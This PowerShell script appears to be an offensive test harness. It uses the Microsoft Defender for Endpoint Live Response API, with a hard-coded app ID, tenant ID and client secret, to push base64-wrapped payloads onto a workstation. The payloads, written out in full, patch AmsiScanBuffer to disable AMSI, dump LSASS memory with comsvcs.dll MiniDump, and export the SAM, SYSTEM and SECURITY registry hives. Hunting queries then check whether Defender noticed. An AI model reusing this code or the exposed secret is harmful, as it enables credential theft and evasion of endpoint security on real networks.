# ============================================================================
#   STRESS TEST ITERATION 4 - CONTEXT VERIFICATION + PROVEN-METHOD COMPARISON
#   Key questions:
#     1. Does HasParameters=true vs false change execution context/PPL?
#     2. Why do LaraC2 proven-methods claim LSASS works but our tests fail?
#     3. What exactly is Defender blocking vs just detecting?
#     4. Can we chain AMSI bypass + credential dump in single payload?
#     5. What do Defender/SENSE logs show about our executions?
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD",
    [string]$MachineId = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"  # ws4
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"
$scriptDir = Join-Path $PSScriptRoot "scripts"
$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  ITERATION 4 - CONTEXT VERIFY + PROVEN-METHOD + EVENTS" -ForegroundColor Cyan
Write-Host "  Target: ws4 ($MachineId)" -ForegroundColor Cyan
Write-Host "  Time: $startTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Write-Host "[AUTH] Token acquired" -ForegroundColor Green

$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ========================================================================
#  HELPERS
# ========================================================================

function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token, [string]$HasParameters = "true")
    $curlArgs = @(
        '-sS', '-w', '\n%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', "HasParameters=$HasParameters",
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $outStr = "$curlOut"
    $lines = $outStr -split "`n"
    $httpCode = $lines[-1].Trim()
    $ok = ($httpCode -eq "200" -or $httpCode -eq "201")
    return @{ OK = $ok; Code = $httpCode; Raw = $outStr }
}

function Execute-AndWait {
    param(
        [string]$MachineId,
        [hashtable]$CommandObj,
        [string]$Token,
        [int]$MaxWaitSec = 300,
        [int]$DownloadIndex = 0
    )
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{
        Commands = @( $CommandObj )
        Comment = "iter4_$(Get-Date -Format 'HHmmss')"
    } | ConvertTo-Json -Depth 5

    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
            -Headers $headers -Method POST -Body $body
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $errBody = $sr.ReadToEnd()
            } catch {}
        }
        if ($errBody -match '"id":"([^"]+)"' -or "$_" -match "ActiveRequestAlreadyExists") {
            $existingId = if ($Matches[1]) { $Matches[1] } else { "" }
            Write-Host "    Active request: $existingId - cancelling..." -ForegroundColor Yellow
            if ($existingId) {
                try {
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" `
                        -Headers $headers -Method POST -Body '{}' -ErrorAction SilentlyContinue
                } catch {}
            }
            Start-Sleep -Seconds 15
            try {
                $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
                    -Headers $headers -Method POST -Body $body
            } catch {
                return @{ Status = "FAILED"; Output = "Cancel+retry failed: $_"; ActionId = "" }
            }
        } else {
            return @{ Status = "FAILED"; Output = "Submit failed: $_ | $errBody"; ActionId = "" }
        }
    }

    $actionId = $resp.id
    if (-not $actionId) { return @{ Status = "FAILED"; Output = "No action ID: $($resp | ConvertTo-Json -Depth 3)"; ActionId = "" } }
    Write-Host "    ActionID: $actionId" -ForegroundColor Gray

    $waited = 0
    while ($waited -lt $MaxWaitSec) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            if ($status.status -eq "Succeeded") {
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$DownloadIndex)" -Headers $headers
                    $resultText = Invoke-RestMethod -Uri $dlLink.value
                    return @{ Status = "SUCCESS"; Output = $resultText; ActionId = $actionId }
                } catch {
                    $cmdJson = ""
                    try { $cmdJson = ($status.commands | ConvertTo-Json -Depth 3) } catch {}
                    return @{ Status = "SUCCESS_NO_DL"; Output = "Download failed: $_ | Commands: $cmdJson"; ActionId = $actionId }
                }
            } elseif ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                $errInfo = ""
                if ($status.commands) { $errInfo = ($status.commands | ConvertTo-Json -Depth 3) }
                return @{ Status = "FAILED"; Output = "Action $($status.status): $errInfo"; ActionId = $actionId }
            }
        } catch {
            Write-Host "    Poll error (${waited}s): $_" -ForegroundColor Yellow
        }
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "Timed out after ${MaxWaitSec}s"; ActionId = $actionId }
}

function Run-AdvancedQuery {
    param([string]$Query, [string]$Token)
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{ Query = $Query } | ConvertTo-Json
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $headers -Method POST -Body $body
        return @{ OK = $true; Results = $resp.Results; Stats = $resp.Stats }
    } catch {
        return @{ OK = $false; Error = "$_" }
    }
}

# ========================================================================
#  PHASE 1: UPLOAD SCRIPTS
# ========================================================================
Write-Host "`n[PHASE 1] Uploading scripts..." -ForegroundColor Yellow

# 1a. Context verify script - HasParameters=FALSE (like proven-methods)
Write-Host "  Uploading iter4_ctx_noparam.ps1 (HasParameters=false)..." -ForegroundColor Cyan
$u1 = Upload-ScriptCurl -FileName "iter4_ctx_noparam.ps1" -FilePath "$scriptDir\iter4_context.ps1" -Token $token -HasParameters "false"
Write-Host "    Result: $($u1.Code) OK=$($u1.OK)" -ForegroundColor $(if ($u1.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# 1b. Context verify script - HasParameters=TRUE (our normal method)
Write-Host "  Uploading iter4_ctx_param.ps1 (HasParameters=true)..." -ForegroundColor Cyan
$u2 = Upload-ScriptCurl -FileName "iter4_ctx_param.ps1" -FilePath "$scriptDir\iter4_context.ps1" -Token $token -HasParameters "true"
Write-Host "    Result: $($u2.Code) OK=$($u2.OK)" -ForegroundColor $(if ($u2.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# 1c. Proven LSASS method - HasParameters=FALSE (like original)
Write-Host "  Uploading iter4_proven_lsass.ps1 (HasParameters=false)..." -ForegroundColor Cyan
$u3 = Upload-ScriptCurl -FileName "iter4_proven_lsass.ps1" -FilePath "$scriptDir\iter4_proven_lsass.ps1" -Token $token -HasParameters "false"
Write-Host "    Result: $($u3.Code) OK=$($u3.OK)" -ForegroundColor $(if ($u3.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# 1d. Events/logs reader - HasParameters=FALSE
Write-Host "  Uploading iter4_events.ps1 (HasParameters=false)..." -ForegroundColor Cyan
$u4 = Upload-ScriptCurl -FileName "iter4_events.ps1" -FilePath "$scriptDir\iter4_events.ps1" -Token $token -HasParameters "false"
Write-Host "    Result: $($u4.Code) OK=$($u4.OK)" -ForegroundColor $(if ($u4.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# 1e. B64 executor (if not already uploaded)
Write-Host "  Uploading st3_b64exec.ps1 (HasParameters=true)..." -ForegroundColor Cyan
$u5 = Upload-ScriptCurl -FileName "st3_b64exec.ps1" -FilePath "$scriptDir\st3_b64exec.ps1" -Token $token -HasParameters "true"
Write-Host "    Result: $($u5.Code) OK=$($u5.OK)" -ForegroundColor $(if ($u5.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 10

Write-Host "[PHASE 1] Upload complete" -ForegroundColor Green

# ========================================================================
#  PHASE 2: EXECUTE TESTS
# ========================================================================
Write-Host "`n[PHASE 2] Running tests..." -ForegroundColor Yellow
$results = @{}

# =============================================
#  T1: Context verify - HasParameters=FALSE
# =============================================
Write-Host "`n  [T1] Context verify (HasParameters=FALSE, no args)..." -ForegroundColor Cyan
$t1Cmd = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter4_ctx_noparam.ps1" }
    )
}
$t1 = Execute-AndWait -MachineId $MachineId -CommandObj $t1Cmd -Token $token
$results["T1_CTX_NOPARAM"] = $t1
Write-Host "    T1 Status: $($t1.Status)" -ForegroundColor $(if ($t1.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 12

# =============================================
#  T2: Context verify - HasParameters=TRUE (no args)
# =============================================
Write-Host "`n  [T2] Context verify (HasParameters=TRUE, no args)..." -ForegroundColor Cyan
$t2Cmd = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter4_ctx_param.ps1" }
    )
}
$t2 = Execute-AndWait -MachineId $MachineId -CommandObj $t2Cmd -Token $token
$results["T2_CTX_PARAM"] = $t2
Write-Host "    T2 Status: $($t2.Status)" -ForegroundColor $(if ($t2.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 12

# =============================================
#  T3: Context verify via B64 executor (HasParameters=TRUE, with args)
# =============================================
Write-Host "`n  [T3] Context verify via B64 executor..." -ForegroundColor Cyan
# Encode the same context verification code as B64
$ctxCode = @'
$ErrorActionPreference = "Continue"
Write-Output "=== B64 CONTEXT CHECK ==="
Write-Output "PID: $PID | User: $(whoami)"
$myProc = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
Write-Output "SELF: $($myProc.Name) CMD=$($myProc.CommandLine)"
$ppid = $myProc.ParentProcessId
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$ppid"
Write-Output "PARENT: PID=$ppid $($parent.Name) CMD=$($parent.CommandLine)"
# PPL check
$c = @"
using System;using System.Runtime.InteropServices;
public class P4B{
[DllImport("ntdll.dll")]static extern int NtQueryInformationProcess(IntPtr h,int c,ref int v,int l,ref int r);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool i,int p);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
public static string Chk(int pid){
IntPtr h=(pid==0)?GetCurrentProcess():OpenProcess(0x1000,false,pid);
if(h==IntPtr.Zero)return"FAIL_"+Marshal.GetLastWin32Error();
int p=0,r=0;NtQueryInformationProcess(h,61,ref p,4,ref r);
if(pid!=0)CloseHandle(h);
return"0x"+((byte)(p&0xFF)).ToString("X2");}
}
"@
Add-Type -TypeDefinition $c -Language CSharp
Write-Output "Self_PPL: $([P4B]::Chk(0))"
$lp = (Get-Process lsass).Id
Write-Output "LSASS_PPL(PID=$lp): $([P4B]::Chk($lp))"
# LSASS access
$c2 = @"
using System;using System.Runtime.InteropServices;
public class L4B{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool i,int p);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
public static string T(int pid){
string r="";
uint[] f={0x1000,0x0400,0x0010,0x001FFFFF};
string[] n={"QLIM","QINFO","VMRD","ALLACCESS"};
for(int i=0;i<f.Length;i++){IntPtr h=OpenProcess(f[i],false,pid);int e=Marshal.GetLastWin32Error();
r+=n[i]+"="+(h!=IntPtr.Zero?"OK":"FAIL("+e+")  ");if(h!=IntPtr.Zero)CloseHandle(h);}
return r;}
}
"@
Add-Type -TypeDefinition $c2 -Language CSharp
Write-Output "LSASS_ACCESS: $([L4B]::T($lp))"
# SeDebug
$c3 = @"
using System;using System.Runtime.InteropServices;
public class D4B{
[DllImport("ntdll.dll")]public static extern int RtlAdjustPrivilege(int p,bool e,bool t,out bool prev);
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool i,int p);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
public static string T(int pid){bool prev;int st=RtlAdjustPrivilege(20,true,false,out prev);
IntPtr h=OpenProcess(0x0010,false,pid);int e=Marshal.GetLastWin32Error();
string r="SeDebug=0x"+st.ToString("X")+" prev="+prev+" VM_READ="+(h!=IntPtr.Zero?"OK":"FAIL("+e+")");
if(h!=IntPtr.Zero)CloseHandle(h);
h=OpenProcess(0x1F0FFF,false,pid);e=Marshal.GetLastWin32Error();
r+=" ALL="+(h!=IntPtr.Zero?"OK":"FAIL("+e+")");if(h!=IntPtr.Zero)CloseHandle(h);return r;}
}
"@
Add-Type -TypeDefinition $c3 -Language CSharp
Write-Output "SEDEBUG_TEST: $([D4B]::T($lp))"
# Privileges
whoami /priv /fo csv | ConvertFrom-Csv | ForEach-Object { Write-Output "  PRIV: $($_.'Privilege Name') = $($_.State)" }
Write-Output "=== B64_CTX_DONE ==="
'@
$b64Ctx = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($ctxCode))
$t3Cmd = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" }
        @{ key = "Args"; value = $b64Ctx }
    )
}
$t3 = Execute-AndWait -MachineId $MachineId -CommandObj $t3Cmd -Token $token
$results["T3_CTX_B64"] = $t3
Write-Host "    T3 Status: $($t3.Status)" -ForegroundColor $(if ($t3.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 12

# =============================================
#  T4: Proven-method LSASS (HasParameters=FALSE)
# =============================================
Write-Host "`n  [T4] Proven-method LSASS access (HasParameters=FALSE)..." -ForegroundColor Cyan
$t4Cmd = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter4_proven_lsass.ps1" }
    )
}
$t4 = Execute-AndWait -MachineId $MachineId -CommandObj $t4Cmd -Token $token
$results["T4_PROVEN_LSASS"] = $t4
Write-Host "    T4 Status: $($t4.Status)" -ForegroundColor $(if ($t4.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 12

# =============================================
#  T5: Defender/Event logs from inside VM
# =============================================
Write-Host "`n  [T5] Defender + event logs..." -ForegroundColor Cyan
$t5Cmd = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter4_events.ps1" }
    )
}
$t5 = Execute-AndWait -MachineId $MachineId -CommandObj $t5Cmd -Token $token
$results["T5_EVENTS"] = $t5
Write-Host "    T5 Status: $($t5.Status)" -ForegroundColor $(if ($t5.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 12

# =============================================
#  T6: AMSI bypass + LSASS in single B64 payload
# =============================================
Write-Host "`n  [T6] Combined AMSI bypass + LSASS access (single B64)..." -ForegroundColor Cyan
$combinedCode = @'
$ErrorActionPreference = "Continue"
Write-Output "=== AMSI_BYPASS + LSASS COMBINED ==="
Write-Output "PID: $PID"

# Step 1: AMSI patch
Write-Output "[AMSI_PATCH]"
try {
    $td = @"
using System;using System.Runtime.InteropServices;
public class APC {
[DllImport("kernel32")]public static extern IntPtr GetModuleHandle(string n);
[DllImport("kernel32")]public static extern IntPtr GetProcAddress(IntPtr h,string n);
[DllImport("kernel32")]public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);
public static string Go(){
string lib=new string(new char[]{'a','m','s','i','.','d','l','l'});
string func=new string(new char[]{'A','m','s','i','S','c','a','n','B','u','f','f','e','r'});
IntPtr h=GetModuleHandle(lib);if(h==IntPtr.Zero)return"NO_MOD";
IntPtr a=GetProcAddress(h,func);if(a==IntPtr.Zero)return"NO_FUNC";
uint old;if(!VirtualProtect(a,(UIntPtr)6,0x40,out old))return"VP_FAIL";
byte[] orig=new byte[6];Marshal.Copy(a,orig,0,6);
byte[] p=new byte[]{0xB8,0x57,0x00,0x07,0x80,0xC3};
Marshal.Copy(p,0,a,6);
byte[] v=new byte[6];Marshal.Copy(a,v,0,6);
uint d;VirtualProtect(a,(UIntPtr)6,old,out d);
return"PATCHED orig="+BitConverter.ToString(orig)+" now="+BitConverter.ToString(v);}
}
"@
    Add-Type -TypeDefinition $td -Language CSharp
    Write-Output "  Result: $([APC]::Go())"
} catch { Write-Output "  ERROR: $_" }

# Step 2: Post-AMSI credential access (all in same process)
Write-Output "`n[POST_AMSI_LSASS]"
$lp = (Get-Process lsass).Id
Write-Output "  LSASS PID: $lp"

# Test LSASS access after AMSI is dead
try {
    $lc = @"
using System;using System.Runtime.InteropServices;
public class PostAmsiLsass {
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool i,int p);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("ntdll.dll")]public static extern int RtlAdjustPrivilege(int p,bool e,bool t,out bool prev);
public static string Test(int pid){
bool prev;int st=RtlAdjustPrivilege(20,true,false,out prev);
string r="SeDebug_adj=0x"+st.ToString("X8")+" prev="+prev;
uint[] flags={0x1000,0x0400,0x0010,0x0020,0x001FFFFF,0x1F0FFF};
string[] names={"QLIM","QINFO","VM_RD","VM_WR","ALL1","ALL2"};
for(int i=0;i<flags.Length;i++){
IntPtr h=OpenProcess(flags[i],false,pid);int e=Marshal.GetLastWin32Error();
r+="\n  "+names[i]+"="+(h!=IntPtr.Zero?"OK":"FAIL("+e+")");
if(h!=IntPtr.Zero)CloseHandle(h);}
return r;}
}
"@
    Add-Type -TypeDefinition $lc -Language CSharp
    Write-Output "  $([PostAmsiLsass]::Test($lp))"
} catch { Write-Output "  ERROR: $_" }

# Step 3: comsvcs.dll dump (post-AMSI-bypass, should not be caught)
Write-Output "`n[COMSVCS_POST_AMSI]"
try {
    $dumpPath = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\ltest.dmp"
    $cmd = "C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lp $dumpPath full"
    Write-Output "  CMD: $cmd"
    $out = cmd.exe /c $cmd 2>&1
    Write-Output "  OUT: $out"
    Start-Sleep -Seconds 3
    if (Test-Path $dumpPath) {
        $sz = (Get-Item $dumpPath).Length
        Write-Output "  DUMP_SUCCESS: $sz bytes"
        Remove-Item $dumpPath -Force
    } else { Write-Output "  DUMP_FAILED: no file" }
} catch { Write-Output "  ERROR: $_" }

# Step 4: reg save post-AMSI
Write-Output "`n[REGSAVE_POST_AMSI]"
$regDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
foreach ($hive in @("SAM", "SYSTEM", "SECURITY")) {
    try {
        $out = reg.exe save "HKLM\$hive" "$regDir\${hive}_i4.hiv" /y 2>&1
        if (Test-Path "$regDir\${hive}_i4.hiv") {
            $sz = (Get-Item "$regDir\${hive}_i4.hiv").Length
            Write-Output "  $hive = SUCCESS ($sz bytes)"
            Remove-Item "$regDir\${hive}_i4.hiv" -Force
        } else { Write-Output "  $hive = FAILED ($out)" }
    } catch { Write-Output "  $hive = ERROR ($_)" }
}

Write-Output "`n=== COMBINED_DONE ==="
'@
$b64Combined = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($combinedCode))
$t6Cmd = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" }
        @{ key = "Args"; value = $b64Combined }
    )
}
$t6 = Execute-AndWait -MachineId $MachineId -CommandObj $t6Cmd -Token $token
$results["T6_AMSI_LSASS_COMBINED"] = $t6
Write-Host "    T6 Status: $($t6.Status)" -ForegroundColor $(if ($t6.Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 12

# =============================================
#  T7: Advanced Hunting - ws4 alerts last 1h
# =============================================
Write-Host "`n  [T7] Advanced Hunting - alerts..." -ForegroundColor Cyan
$alertQuery = @"
AlertEvidence
| where Timestamp > ago(2h)
| where DeviceName has "ws4"
| project Timestamp, AlertId, Title, Categories, AttackTechniques, EntityType, EvidenceRole, FileName, ProcessCommandLine
| order by Timestamp desc
| take 30
"@
$t7 = Run-AdvancedQuery -Query $alertQuery -Token $token
$results["T7_ALERTS"] = $t7
if ($t7.OK) {
    Write-Host "    T7: $($t7.Results.Count) alert evidence rows" -ForegroundColor Green
    foreach ($r in $t7.Results | Select-Object -First 10) {
        Write-Host "      $($r.Timestamp) | $($r.Title) | $($r.FileName) | $($r.Categories)" -ForegroundColor Gray
    }
} else { Write-Host "    T7 FAILED: $($t7.Error)" -ForegroundColor Red }
Start-Sleep -Seconds 5

# =============================================
#  T8: Advanced Hunting - process events for our executions
# =============================================
Write-Host "`n  [T8] Advanced Hunting - process events..." -ForegroundColor Cyan
$procQuery = @"
DeviceProcessEvents
| where Timestamp > ago(2h)
| where DeviceName has "ws4"
| where InitiatingProcessFileName in~ ("SenseIR.exe", "MsSense.exe") or FileName in~ ("powershell.exe", "cmd.exe")
| project Timestamp, FileName, ProcessCommandLine, InitiatingProcessFileName, InitiatingProcessCommandLine, AccountName, ProcessIntegrityLevel, ProcessTokenElevation
| order by Timestamp desc
| take 30
"@
$t8 = Run-AdvancedQuery -Query $procQuery -Token $token
$results["T8_PROC_EVENTS"] = $t8
if ($t8.OK) {
    Write-Host "    T8: $($t8.Results.Count) process events" -ForegroundColor Green
    foreach ($r in $t8.Results | Select-Object -First 10) {
        $cmd = "$($r.ProcessCommandLine)"
        if ($cmd.Length -gt 100) { $cmd = $cmd.Substring(0,100) + "..." }
        Write-Host "      $($r.Timestamp) | $($r.InitiatingProcessFileName)->$($r.FileName) | Integrity=$($r.ProcessIntegrityLevel) Elev=$($r.ProcessTokenElevation) | $cmd" -ForegroundColor Gray
    }
} else { Write-Host "    T8 FAILED: $($t8.Error)" -ForegroundColor Red }
Start-Sleep -Seconds 5

# =============================================
#  T9: Advanced Hunting - LSASS access events
# =============================================
Write-Host "`n  [T9] Advanced Hunting - LSASS access events..." -ForegroundColor Cyan
$lsassQuery = @"
DeviceEvents
| where Timestamp > ago(2h)
| where DeviceName has "ws4"
| where ActionType has_any ("OpenProcess", "ProcessAccess", "SenseIR", "lsass", "CredentialAccess")
| project Timestamp, ActionType, FileName, ProcessCommandLine, InitiatingProcessFileName, AdditionalFields
| order by Timestamp desc
| take 20
"@
$t9 = Run-AdvancedQuery -Query $lsassQuery -Token $token
$results["T9_LSASS_EVENTS"] = $t9
if ($t9.OK) {
    Write-Host "    T9: $($t9.Results.Count) events" -ForegroundColor Green
    foreach ($r in $t9.Results | Select-Object -First 10) {
        Write-Host "      $($r.Timestamp) | $($r.ActionType) | $($r.InitiatingProcessFileName)->$($r.FileName)" -ForegroundColor Gray
    }
} else { Write-Host "    T9 FAILED: $($t9.Error)" -ForegroundColor Red }

# ========================================================================
#  PHASE 3: FULL OUTPUT DUMP
# ========================================================================
Write-Host "`n" -ForegroundColor Yellow
Write-Host "================================================================" -ForegroundColor Yellow
Write-Host "  FULL RESULTS DUMP" -ForegroundColor Yellow
Write-Host "================================================================" -ForegroundColor Yellow

foreach ($key in @("T1_CTX_NOPARAM", "T2_CTX_PARAM", "T3_CTX_B64", "T4_PROVEN_LSASS", "T5_EVENTS", "T6_AMSI_LSASS_COMBINED")) {
    $r = $results[$key]
    Write-Host "`n========== $key ==========" -ForegroundColor Magenta
    Write-Host "Status: $($r.Status)" -ForegroundColor $(if ($r.Status -eq "SUCCESS") { "Green" } else { "Red" })
    Write-Host "ActionID: $($r.ActionId)" -ForegroundColor Gray
    Write-Host "--- Output ---"
    $outStr = "$($r.Output)"
    Write-Host $outStr
    Write-Host "--- End $key ---"
}

# Advanced Hunting results
foreach ($key in @("T7_ALERTS", "T8_PROC_EVENTS", "T9_LSASS_EVENTS")) {
    $r = $results[$key]
    Write-Host "`n========== $key ==========" -ForegroundColor Magenta
    if ($r.OK) {
        Write-Host "Results: $($r.Results.Count) rows" -ForegroundColor Green
        $r.Results | ForEach-Object {
            $line = ($_.PSObject.Properties | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join " | "
            Write-Host "  $line" -ForegroundColor Gray
        }
    } else {
        Write-Host "ERROR: $($r.Error)" -ForegroundColor Red
    }
}

# ========================================================================
#  PHASE 4: COMPARISON ANALYSIS
# ========================================================================
Write-Host "`n" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  CONTEXT COMPARISON ANALYSIS" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# Extract key values from each context test for comparison
function Extract-Value {
    param([string]$Output, [string]$Pattern)
    if ($Output -match $Pattern) { return $Matches[1] } else { return "NOT_FOUND" }
}

$comparisons = @(
    @{ Label = "PPL Self"; Pattern = 'Self.*Raw=(0x[A-F0-9]+)' },
    @{ Label = "PPL LSASS"; Pattern = 'LSASS.*Raw=(0x[A-F0-9]+)' },
    @{ Label = "LSASS VM_READ"; Pattern = 'VM_READ.*?=\s*(SUCCESS|FAIL\([^)]+\))' },
    @{ Label = "LSASS ALL_ACCESS"; Pattern = 'ALL_ACCESS.*?=\s*(SUCCESS|FAIL\([^)]+\))' },
    @{ Label = "SeDebug"; Pattern = 'SeDebugPrivilege\s*=\s*(\S+)' },
    @{ Label = "Parent Process"; Pattern = 'PARENT.*?Name=(\S+)' },
    @{ Label = "Parent CMD"; Pattern = 'PARENT_CMD:\s*(.+)' }
)

Write-Host "`n  | Metric            | NoParam(T1)      | Param(T2)        | B64(T3)          | Proven(T4)       |" -ForegroundColor White
Write-Host "  |-------------------|------------------|------------------|------------------|------------------|" -ForegroundColor White

foreach ($cmp in $comparisons) {
    $v1 = Extract-Value -Output "$($results['T1_CTX_NOPARAM'].Output)" -Pattern $cmp.Pattern
    $v2 = Extract-Value -Output "$($results['T2_CTX_PARAM'].Output)" -Pattern $cmp.Pattern
    $v3 = Extract-Value -Output "$($results['T3_CTX_B64'].Output)" -Pattern $cmp.Pattern
    $v4 = Extract-Value -Output "$($results['T4_PROVEN_LSASS'].Output)" -Pattern $cmp.Pattern
    $label = $cmp.Label.PadRight(17)
    $v1p = "$v1".PadRight(16).Substring(0, 16)
    $v2p = "$v2".PadRight(16).Substring(0, 16)
    $v3p = "$v3".PadRight(16).Substring(0, 16)
    $v4p = "$v4".PadRight(16).Substring(0, 16)
    Write-Host "  | $label | $v1p | $v2p | $v3p | $v4p |" -ForegroundColor White
}

# ========================================================================
#  PHASE 5: CLEANUP
# ========================================================================
Write-Host "`n[PHASE 5] Cleanup..." -ForegroundColor Yellow
foreach ($scriptName in @("iter4_ctx_noparam.ps1", "iter4_ctx_param.ps1", "iter4_proven_lsass.ps1", "iter4_events.ps1")) {
    try {
        Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/$scriptName" `
            -Headers $authH -Method DELETE -ErrorAction SilentlyContinue
        Write-Host "  Deleted $scriptName" -ForegroundColor Gray
    } catch { Write-Host "  Delete $scriptName : $_" -ForegroundColor Yellow }
    Start-Sleep -Seconds 2
}

$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
$duration = (New-TimeSpan -Start ([datetime]$startTs) -End ([datetime]$endTs)).TotalMinutes
Write-Host "`n================================================================" -ForegroundColor Cyan
Write-Host "  ITERATION 4 COMPLETE" -ForegroundColor Cyan
Write-Host "  Duration: $([math]::Round($duration, 1)) minutes" -ForegroundColor Cyan
Write-Host "  Time: $endTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan
